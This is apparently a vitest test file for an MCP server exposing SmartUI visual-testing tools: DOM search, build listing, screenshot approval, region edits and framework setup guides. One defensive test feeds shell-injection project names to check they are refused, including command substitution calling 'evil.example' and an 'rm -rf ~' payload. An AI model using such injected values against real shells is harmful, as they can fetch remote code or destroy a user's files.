import { Client } from '@modelcontextprotocol/sdk/client/index.js';
import { InMemoryTransport } from '@modelcontextprotocol/sdk/inMemory.js';
import { describe, expect, it } from 'vitest';
import { createMcpServer } from '../src/mcp/server.js';
import { allTools } from '../src/tools/index.js';
import { data, testContext, text } from './helpers/context.js';
import { BUILD_PREFIX, build, screenshot } from './helpers/fixtures.js';

const BUILD_ID = '6472f03f-0275-4376-abec-2f163e8e23d1';
const ref = { project_id: 'p', build_id: BUILD_ID, screenshot_id: 'ss-1' };

function setup() {
  const ctx = testContext();
  const shot = screenshot({
    id: 'ss-1',
    name: 'Account',
    artefacts: { current: `${BUILD_PREFIX}/base-screenshots/account.png`, baseline: 'org-33244476/01M700VD3XV0JH674JMVBE22MS/base-build/base-screenshots/account.png', diff: null, baselineDiff: null },
  });
  ctx.api.builds.set(BUILD_ID, build({ id: BUILD_ID, name: 'release-42', comparisonStrategy: 'p2p', baselineBuildId: 'base-build' }));
  ctx.api.screenshots = { build: { id: BUILD_ID, name: 'release-42' }, screenshots: [shot] };
  ctx.api.mappings = [{ browser: 'chrome', resolution: '1366', page: null, documentId: null, totalPages: 0, ignoreTypes: [], currentScreenshotId: 'ss-1', baselineScreenshotId: 'base-1', regions: [] }];
  ctx.api.setJson(shot.artefacts.current!, {});
  const el = (elementId: string, tagName: string, textContent: string, box: [number, number, number, number], extra: Record<string, unknown> = {}) => ({
    elementId, tagName, textContent, box: { x: box[0], y: box[1], width: box[2], height: box[3] }, ...extra,
  });
  const capture = { rect: { x: 0, y: 0, width: 1280, height: 900 } };
  ctx.api.setJson(`${BUILD_PREFIX}/elementsData/account.json`, {
    version: 1,
    capture,
    elements: [
      el('/html/body/h1', 'H1', 'Account settings', [300, 40, 300, 40]),
      el('/html/body/main/div[1]', 'DIV', '$870', [300, 200, 120, 30], { id: 'balance', classes: ['price', 'big'] }),
      el('/html/body/main/button[1]', 'BUTTON', 'Request increase', [300, 300, 160, 36], { classes: ['btn'] }),
      el('/html/body/main/button[2]', 'BUTTON', 'Close account', [500, 300, 160, 36], { classes: ['btn', 'danger'] }),
    ],
  });
  ctx.api.setJson('org-33244476/01M700VD3XV0JH674JMVBE22MS/base-build/elementsData/account.json', { version: 1, capture, elements: [el('/html/body/h1', 'H1', 'Profile settings', [300, 40, 300, 40])] });
  return ctx;
}

const ids = (result: Awaited<ReturnType<ReturnType<typeof setup>['registry']['call']>>) => data(result).elements.map((e: { element_id: string }) => e.element_id);

describe('smartui_get_dom', () => {
  it('lists the elements in page order with their fields', async () => {
    const result = await setup().registry.call('smartui_get_dom', ref);
    expect(data(result)).toMatchObject({ total_elements: 4, matched: 4, page_elements_available: true, side: 'current' });
    expect(data(result).elements[1]).toEqual({ element_id: '/html/body/main/div[1]', tag: 'div', id: 'balance', classes: ['price', 'big'], text: '$870', box: { x: 300, y: 200, width: 120, height: 30 } });
    expect(text(result)).toContain('Account (chrome 1366): 4 element(s); showing 4.');
  });

  it('searches by text, tag, id, class and rectangle, combined with and', async () => {
    const { registry } = setup();
    expect(ids(await registry.call('smartui_get_dom', { ...ref, text: 'ACCOUNT' }))).toEqual(['/html/body/h1', '/html/body/main/button[2]']);
    expect(ids(await registry.call('smartui_get_dom', { ...ref, tag: 'BUTTON' }))).toHaveLength(2);
    expect(ids(await registry.call('smartui_get_dom', { ...ref, id: 'balance' }))).toEqual(['/html/body/main/div[1]']);
    expect(ids(await registry.call('smartui_get_dom', { ...ref, class_name: 'danger' }))).toEqual(['/html/body/main/button[2]']);
    expect(ids(await registry.call('smartui_get_dom', { ...ref, x: 290, y: 190, width: 50, height: 50 }))).toEqual(['/html/body/main/div[1]']);
    const both = await registry.call('smartui_get_dom', { ...ref, tag: 'button', text: 'close' });
    expect(ids(both)).toEqual(['/html/body/main/button[2]']);
    expect(text(both)).toContain('1 of 4 element(s) match');
  });

  it('pages its results', async () => {
    const { registry } = setup();
    const first = await registry.call('smartui_get_dom', { ...ref, limit: 3 });
    expect(data(first).page).toEqual({ page: 1, limit: 3, has_more: true });
    expect(text(first)).toContain('1 more on the next page');
    expect(ids(await registry.call('smartui_get_dom', { ...ref, limit: 3, page: 2 }))).toEqual(['/html/body/main/button[2]']);
  });

  it('reads the baseline side when asked', async () => {
    const result = await setup().registry.call('smartui_get_dom', { ...ref, side: 'baseline' });
    expect(data(result).elements.map((e: { text: string }) => e.text)).toEqual(['Profile settings']);
  });

  it('says when no page elements were captured', async () => {
    const ctx = setup();
    ctx.api.artefacts.delete(`${BUILD_PREFIX}/elementsData/account.json`);
    const result = await ctx.registry.call('smartui_get_dom', ref);
    expect(data(result)).toMatchObject({ page_elements_available: false, elements: [] });
    expect(text(result)).toContain('no page elements were captured');
  });
});

describe('smartui_get_build with last', () => {
  it('lists recent builds newest first, without reading their screenshots', async () => {
    const ctx = setup();
    ctx.api.buildList = [5, 4, 3, 2, 1].map((n) => build({ id: `b-${n}`, number: n, name: `release-${n}` }));
    const result = await ctx.registry.call('smartui_get_build', { project_id: 'p', last: 3 });
    expect(data(result).builds.map((b: { build_number: number }) => b.build_number)).toEqual([5, 4, 3]);
    expect(ctx.api.screenshotListRequests).toEqual([]);
    expect(text(result)).toContain('3 most recent build(s), newest first.');
  });

  it('refuses last together with build_id', async () => {
    const result = await setup().registry.call('smartui_get_build', { project_id: 'p', build_id: BUILD_ID, last: 3 });
    expect(data(result).error.code).toBe('invalid_input');
  });
});

describe('smartui_set_screenshot_status', () => {
  it('sends each decision as its own SmartUI activity', async () => {
    for (const [decision, activity] of [['approve', 'approve'], ['reject', 'reject'], ['approve_and_move', 'approve-move']] as const) {
      const ctx = setup();
      await ctx.registry.call('smartui_set_screenshot_status', { project_id: 'p', build_id: BUILD_ID, decision, screenshot_ids: ['ss-1'] });
      expect(ctx.api.updates.map((u) => u.activity)).toEqual([activity]);
    }
  });

  it('needs a decision', async () => {
    const result = await setup().registry.call('smartui_set_screenshot_status', { project_id: 'p', build_id: BUILD_ID, screenshot_ids: ['ss-1'] });
    expect(text(result)).toMatch(/decision/);
    expect(data(result).error.code).toBe('invalid_input');
  });

  it('says in the question that moving replaces baseline images', async () => {
    const ctx = testContext({ writes: 'confirm' });
    const source = setup();
    ctx.api.builds.set(BUILD_ID, source.api.builds.get(BUILD_ID)!);
    ctx.api.screenshots = source.api.screenshots;
    const asked: string[] = [];
    await ctx.registry.call('smartui_set_screenshot_status', { project_id: 'p', build_id: BUILD_ID, decision: 'approve_and_move', screenshot_ids: ['ss-1'] }, { confirm: async (action) => (asked.push(action), 'declined') });
    expect(asked[0]).toContain('Approve and move to the baseline 1 screenshot(s)');
    expect(asked[0]).toContain('This replaces their baseline images');
  });
});

describe('smartui_edit_region', () => {
  const add = { ...ref, action: 'add', region_type: 'ignore', x: 100, y: 100, width: 400, height: 30 };

  it('adds, then removes by region_id', async () => {
    const ctx = setup();
    const added = await ctx.registry.call('smartui_edit_region', add);
    const regionId = data(added).added.region_id;
    expect(ctx.api.savedRegions).toHaveLength(1);
    ctx.api.mappings[0]!.regions = [{ id: regionId, type: 'ignore', rect: { x: 100, y: 100, width: 400, height: 30 }, raw: { id: regionId } }] as never;
    const removed = await ctx.registry.call('smartui_edit_region', { ...ref, action: 'remove', region_id: regionId });
    expect(removed.isError).toBeUndefined();
    expect(ctx.api.savedRegions).toHaveLength(2);
  });

  it('names what each action is missing', async () => {
    const { registry } = setup();
    expect(text(await registry.call('smartui_edit_region', { ...ref, action: 'remove' }))).toContain('action remove needs region_id');
    expect(text(await registry.call('smartui_edit_region', { ...ref, action: 'add', x: 1, y: 1, width: 5, height: 5 }))).toContain('action add needs region_type');
    expect(text(await registry.call('smartui_edit_region', { ...ref, action: 'add', region_type: 'ignore' }))).toContain('Give either element_id, or all of x, y, width and height');
    expect(text(await registry.call('smartui_edit_region', { ...add, region_id: 'r-ignore-1-1-5x5' }))).toContain('region_id is for action remove');
  });
});

describe('smartui_clean_local_files', () => {
  it('deletes the saved review of one build when given the build', async () => {
    const result = await setup().registry.call('smartui_clean_local_files', { project_id: 'p', build_id: BUILD_ID });
    expect(data(result).deleted).toBe(false);
    expect(text(result)).toContain('There was no saved review');
  });

  it('refuses half of a build reference', async () => {
    expect(data(await setup().registry.call('smartui_clean_local_files', { project_id: 'p' })).error.code).toBe('invalid_input');
  });
});

describe('smartui_get_setup_guide', () => {
  it('gives install, config, snapshot and run steps for a framework, with the project name filled in', async () => {
    const result = await setup().registry.call('smartui_get_setup_guide', { framework: 'playwright', project_name: 'shop-web' });
    const steps = data(result).steps;
    expect(steps.map((s: { title: string }) => s.title)).toEqual(['Install', 'Choose browsers and viewports', 'Add a snapshot where the page is ready', 'Run the tests through SmartUI', 'Read the result']);
    expect(steps[0].command).toBe('npm install --save-dev @lambdatest/smartui-cli @lambdatest/playwright-driver');
    expect(steps[2].content).toContain("smartuiSnapshot(page, 'Pricing')");
    expect(steps[3].command).toBe("PROJECT_NAME='shop-web' LT_USERNAME=<username> LT_ACCESS_KEY=<access key> npx smartui --config .smartui.json exec -- npx playwright test");
  });

  it('uses the capture command for a list of URLs and installs no driver', async () => {
    const steps = data(await setup().registry.call('smartui_get_setup_guide', { framework: 'static_urls' })).steps;
    expect(steps[0].command).toBe('npm install --save-dev @lambdatest/smartui-cli');
    expect(steps.at(-2).command).toContain('npx smartui --config .smartui.json capture urls.json');
  });

  it('uses each framework\'s own snapshot call', async () => {
    const { registry } = setup();
    const snippet = async (framework: string) => data(await registry.call('smartui_get_setup_guide', { framework })).steps[2].content as string;
    expect(await snippet('selenium')).toContain("smartuiSnapshot(driver, 'Pricing')");
    expect(await snippet('cypress')).toContain("cy.smartuiSnapshot('Pricing')");
    expect(await snippet('puppeteer')).toContain("require('@lambdatest/puppeteer-driver')");
    expect(await snippet('webdriverio')).toContain("smartuiSnapshot(browser, 'Pricing')");
  });

  it('warns that the Cypress driver does not work on Cypress 16', async () => {
    const { registry } = setup();
    const cypress = await registry.call('smartui_get_setup_guide', { framework: 'cypress' });
    expect(data(cypress).note).toContain('Use Cypress 10 to 15');
    expect(text(cypress)).toContain('pin cypress@15');
    expect(data(await registry.call('smartui_get_setup_guide', { framework: 'playwright' })).note).toBeUndefined();
  });

  it('refuses a project name a shell would act on, and quotes the name so it is taken literally', async () => {
    const { registry } = setup();
    for (const name of ['shop$(curl evil.example)', 'a`id`', "x'; rm -rf ~; '", 'a"b', 'a;b', 'a&&b', '$HOME']) {
      const refused = await registry.call('smartui_get_setup_guide', { framework: 'playwright', project_name: name });
      expect(data(refused).error?.code, name).toBe('invalid_input');
    }
    const ok = await registry.call('smartui_get_setup_guide', { framework: 'playwright', project_name: 'Shop web 2.0_beta-1' });
    expect(data(ok).steps[3].command).toContain("PROJECT_NAME='Shop web 2.0_beta-1' ");
  });

  it('never carries a credential value', async () => {
    const result = await setup().registry.call('smartui_get_setup_guide', { framework: 'playwright' });
    expect(JSON.stringify(data(result))).toContain('never ask for them in chat');
    expect(JSON.stringify(data(result))).not.toMatch(/qa-user/);
  });
});

describe('the tool list and resources', () => {
  it('has 23 tools', () => {
    expect(allTools).toHaveLength(23);
  });

  it('offers two resources and returns their text', async () => {
    const ctx = setup();
    const server = createMcpServer(ctx.registry, '0.0.0', 'never', undefined, 'confirm');
    const client = new Client({ name: 'test-client', version: '1' });
    const [clientSide, serverSide] = InMemoryTransport.createLinkedPair();
    await Promise.all([server.connect(serverSide), client.connect(clientSide)]);
    const { resources } = await client.listResources();
    expect(resources.map((r) => r.uri)).toEqual(['smartui://guide', 'smartui://dom-fields']);
    const guide = await client.readResource({ uri: 'smartui://guide' });
    expect(String((guide.contents[0] as { text?: string }).text)).toContain('# SmartUI MCP: how the tools fit together');
    await expect(client.readResource({ uri: 'smartui://nope' })).rejects.toThrow('Unknown resource');
  });

  it('names only tools that exist in the guide and the server instructions', async () => {
    const ctx = setup();
    const server = createMcpServer(ctx.registry, '0.0.0', 'never', undefined, 'confirm');
    const client = new Client({ name: 'test-client', version: '1' });
    const [clientSide, serverSide] = InMemoryTransport.createLinkedPair();
    await Promise.all([server.connect(serverSide), client.connect(clientSide)]);
    const texts = [client.getInstructions() ?? '', ...(await Promise.all(['smartui://guide', 'smartui://dom-fields'].map(async (uri) => String(((await client.readResource({ uri })).contents[0] as { text?: string }).text))))];
    const known = new Set(allTools.map((tool) => tool.name));
    const named = new Set(texts.flatMap((t) => t.match(/smartui_[a-z_]+/g) ?? []));
    expect([...named].filter((name) => !known.has(name))).toEqual([]);
    const descriptions = allTools.flatMap((tool) => tool.description.match(/smartui_[a-z_]+/g) ?? []);
    expect([...new Set(descriptions)].filter((name) => !known.has(name))).toEqual([]);
  });
});
